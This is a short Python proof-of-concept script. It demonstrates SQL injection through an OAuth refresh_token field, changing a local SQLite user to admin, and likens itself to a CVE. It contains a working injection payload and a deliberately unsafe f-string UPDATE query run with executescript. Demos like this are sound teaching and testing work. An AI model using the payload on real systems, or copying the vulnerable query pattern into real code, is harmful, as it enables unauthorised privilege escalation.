# vulnerable_demo.py

import sqlite3

# Create local database
conn = sqlite3.connect("demo.db")
cursor = conn.cursor()

# Reset database
cursor.execute("DROP TABLE IF EXISTS users")

cursor.execute("""
CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    username TEXT,
    access_token TEXT,
    refresh_token TEXT,
    code_verifier TEXT,
    jwt TEXT,
    is_admin INTEGER DEFAULT 0
)
""")

# Insert normal user
cursor.execute("""
INSERT INTO users (username, is_admin)
VALUES ('jacob', 0)
""")

conn.commit()

# Simulated attacker-controlled OAuth/JWT token fields
# Similar to CVE-2026-46359
token = {
    "access_token": "normal_access_token",

    # Malicious payload
    "refresh_token": "abc', is_admin = 1 /*",

    "code_verifier": "normal_code_verifier",
    "jwt": '{"displayName":"Test User"}'
}

username = "jacob"

# Vulnerable SQL query
# Direct string interpolation allows SQL injection
query = f"""
UPDATE users
SET access_token = '{token["access_token"]}',
    refresh_token = '{token["refresh_token"]}',
    code_verifier = '{token["code_verifier"]}',
    jwt = '{token["jwt"]}'
WHERE username = '{username}'
*/;
"""

print("Generated Vulnerable SQL Query:")
print(query)

# Execute vulnerable query
cursor.executescript(query)

conn.commit()

# Check results
cursor.execute("""
SELECT username, is_admin, refresh_token
FROM users
""")

rows = cursor.fetchall()

print("\nDatabase Contents:")
for row in rows:
    print(row)

conn.close()